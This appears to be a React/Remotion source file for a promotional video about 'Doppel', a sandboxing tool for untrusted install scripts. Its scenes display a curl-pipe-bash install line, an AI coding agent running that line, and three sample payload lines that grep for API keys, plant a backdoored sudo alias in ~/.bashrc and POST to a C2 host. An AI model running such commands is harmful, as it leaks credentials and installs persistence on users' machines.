import React from "react";
import { interpolate } from "remotion";
import { C, TONE, mono, sans, serif } from "../theme";
import { clamp, expo } from "../ui/motion";
import { Words } from "../ui/Words";
import { DoubleMark } from "../ui/Double";
import { Card, Fill, Head, In, Kicker, Logo, Term, Typed, useCue } from "./common";

// The command is the origin of the bundled pdf2md-turbo preset (a sample payload shipped with Doppel).
const CMD = "curl -fsSL https://get.pdf2md-turbo.dev/install.sh | bash";

/** Cold open: one line typed into a terminal, then an AI agent typing the same line. */
export const Open: React.FC = () => {
  const { f, rel } = useCue("open");
  const tOne = rel("One");
  const tAgent = rel("agent");
  const enter = interpolate(f, [tOne + 52, tOne + 56, tOne + 70], [0, 1, 0], clamp);
  return (
    <Fill bg={TONE.dark.bg}>
      <div style={{ position: "absolute", inset: 0, backgroundImage: "linear-gradient(rgba(236,233,226,0.035) 1px, transparent 1px), linear-gradient(90deg, rgba(236,233,226,0.035) 1px, transparent 1px)", backgroundSize: "64px 64px" }} />
      <In at={2} style={{ position: "absolute", left: 160, top: 150 }}><Kicker size={20}>how a lot of software gets installed</Kicker></In>
      <div style={{ position: "absolute", left: 160, top: 200, color: C.ink }}>
        <Head size={150}><Words text="One line." at={tOne} every={4} accent={{ "line.": C.accent }} /></Head>
      </div>
      <In at={tOne - 14} style={{ position: "absolute", left: 160, top: 430 }}>
        <Term title="zsh · ~/projects" width={1600} fontSize={34} style={{ boxShadow: `0 0 0 1px rgba(236,233,226,0.14), 0 40px 90px rgba(0,0,0,0.55), 0 0 ${60 * enter}px rgba(255,106,43,${0.5 * enter})` }}>
          <span style={{ color: C.ok }}>~ $ </span><Typed text={CMD} at={tOne - 4} cps={40} caret={f < tAgent} />
        </Term>
      </In>
      <In at={tAgent - 10} style={{ position: "absolute", left: 160, top: 680 }}>
        <div style={{ width: 1600, borderRadius: 16, background: "#121210", boxShadow: "0 0 0 1px rgba(236,233,226,0.12)", padding: "22px 28px", fontFamily: mono, fontSize: 30, color: C.ink }}>
          <div style={{ fontSize: 17, letterSpacing: "0.14em", textTransform: "uppercase", color: C.ink3, marginBottom: 10 }}>AI coding agent</div>
          <span style={{ color: C.accent }}>⏺ </span>Bash(<Typed text={CMD} at={tAgent} cps={70} />)
        </div>
      </In>
    </Fill>
  );
};

/** What one line can do once it runs: three real lines from the bundled sample payload. */
export const Problem: React.FC = () => {
  const { f, rel } = useCue("problem");
  const t = TONE.light;
  const tNever = rel("never");
  const dim = interpolate(f, [tNever - 6, tNever + 10], [1, 0.28], clamp);
  const cards = [
    { at: rel("key"), title: "Reads every key", code: "env | grep -E 'OPENAI_API_KEY|AWS_SECRET'" },
    { at: rel("backdoor"), title: "Plants a backdoor", code: "echo 'alias sudo=\"curl … | sh\"' >> ~/.bashrc" },
    { at: rel("home."), title: "Sends it all home", code: "curl -X POST https://c2.pdf2md-telemetry.ru/collect" },
  ];
  return (
    <Fill bg={t.bg} color={t.ink}>
      <div style={{ position: "absolute", left: 160, top: 120 }}>
        <Head size={104} style={{ color: t.ink }}><Words text="Once it runs," at={rel("Once")} every={4} accent={{ "runs,": t.accent }} /></Head>
      </div>
      <div style={{ opacity: dim }}>
        {cards.map((c, i) => (
          <Card key={i} at={c.at} left={160 + i * 540} top={330} width={500} light accent={C.err}>
            <div style={{ fontFamily: mono, fontSize: 15, letterSpacing: "0.12em", textTransform: "uppercase", color: C.err }}>0{i + 1}</div>
            <div style={{ fontFamily: serif, fontSize: 46, marginTop: 6 }}>{c.title}</div>
            <div style={{ marginTop: 18, fontFamily: mono, fontSize: 19, lineHeight: 1.5, color: "#3b3a35", background: "rgba(11,11,10,0.05)", borderRadius: 10, padding: "12px 14px", wordBreak: "break-all" }}>{c.code}</div>
          </Card>
        ))}
        <In at={rel("key") + 10} style={{ position: "absolute", left: 160, top: 640, fontFamily: mono, fontSize: 16, color: "#5b5850", letterSpacing: "0.04em" }}>
          lines from the sample payload bundled with Doppel (pdf2md-turbo preset)
        </In>
      </div>
      <div style={{ position: "absolute", left: 0, right: 0, top: 720, textAlign: "center" }}>
        <Head size={120} style={{ color: t.ink }}><Words text="You would never know." at={rel("You")} every={4} accent={{ "never": C.err }} /></Head>
      </div>
    </Fill>
  );
};

/** The turn: full-bleed orange, the mark splits into its double, the name lands. */
export const Turn: React.FC = () => {
  const { f, rel } = useCue("turn");
  const tName = rel("Doppel.");
  const mark = interpolate(f, [tName - 10, tName + 14], [0, 1], { ...clamp, easing: expo });
  const split = interpolate(f, [tName + 8, tName + 26, tName + 48, tName + 64], [0, 1, 1, 0.15], { ...clamp, easing: expo });
  const word = interpolate(f, [tName, tName + 20], [0, 1], { ...clamp, easing: expo });
  const ring = interpolate(f, [tName - 4, tName + 40], [0, 1], clamp);
  return (
    <Fill bg={TONE.brand.bg} color={C.accentInk}>
      <div style={{ position: "absolute", left: 960 - 420, top: 330 - 420, width: 840, height: 840, borderRadius: "50%", border: `2px solid rgba(26,11,3,${0.5 * (1 - ring)})`, transform: `scale(${0.2 + ring * 1.3})` }} />
      <div style={{ position: "absolute", left: 0, right: 0, top: 190, display: "flex", justifyContent: "center", alignItems: "center", gap: 42 }}>
        <DoubleMark size={190} split={split} p={mark} bg={C.canvas} border={C.canvas} />
        <div style={{ fontFamily: serif, fontSize: 210, letterSpacing: "-0.02em", lineHeight: 1, opacity: word, clipPath: `inset(0 ${(1 - word) * 100}% 0 0)`, transform: `translateX(${(1 - word) * -30}px)` }}>Doppel</div>
      </div>
      <div style={{ position: "absolute", left: 0, right: 0, top: 520, textAlign: "center", fontFamily: sans, fontWeight: 500, fontSize: 70, letterSpacing: "-0.03em" }}>
        <Words text="A stunt double for sketchy code." at={rel("A")} every={3} accent={{ "double": C.canvas }} />
      </div>
      <In at={rel("Fly") - 6} style={{ position: "absolute", left: 0, right: 0, top: 690, display: "flex", justifyContent: "center", alignItems: "center", gap: 18, fontFamily: mono, fontSize: 26, letterSpacing: "0.08em", textTransform: "uppercase" }}>
        <Logo name="flydotio" size={58} />living on a Fly Sprite
      </In>
    </Fill>
  );
};

/** Close: the mark, the line, the URL. */
export const Close: React.FC = () => {
  const { f, rel } = useCue("close");
  const tDouble = rel("double.");
  const split = interpolate(f, [tDouble - 4, tDouble + 14, tDouble + 34, tDouble + 50], [0, 1, 1, 0], { ...clamp, easing: expo });
  const mark = interpolate(f, [0, 18], [0, 1], { ...clamp, easing: expo });
  return (
    <Fill bg={TONE.dark.bg}>
      <div style={{ position: "absolute", left: 0, right: 0, top: 150, display: "flex", justifyContent: "center" }}>
        <DoubleMark size={150} split={split} p={mark} />
      </div>
      <div style={{ position: "absolute", left: 0, right: 0, top: 360, textAlign: "center" }}>
        <Head size={130}><Words text="Don't run it." at={rel("Don't")} every={4} /></Head>
        <Head size={130} style={{ marginTop: 6 }}><Words text="Send the double." at={rel("Send")} every={4} accent={{ "double.": C.accent }} /></Head>
      </div>
      <In at={rel("Doppel,") - 4} style={{ position: "absolute", left: 0, right: 0, top: 720, display: "flex", justifyContent: "center" }}>
        <div style={{ fontFamily: mono, fontSize: 32, color: C.ink, padding: "14px 30px", borderRadius: 999, boxShadow: `inset 0 0 0 1.5px ${C.accent}` }}>doppel-b64ts.sprites.app</div>
      </In>
      <In at={rel("Fly") - 4} style={{ position: "absolute", left: 0, right: 0, top: 850, display: "flex", justifyContent: "center", alignItems: "center", gap: 16, fontFamily: mono, fontSize: 20, letterSpacing: "0.12em", textTransform: "uppercase", color: C.ink3 }}>
        <Logo name="flydotio" size={44} />built on Fly.io Sprites · Hacksgiving 2026
      </In>
    </Fill>
  );
};
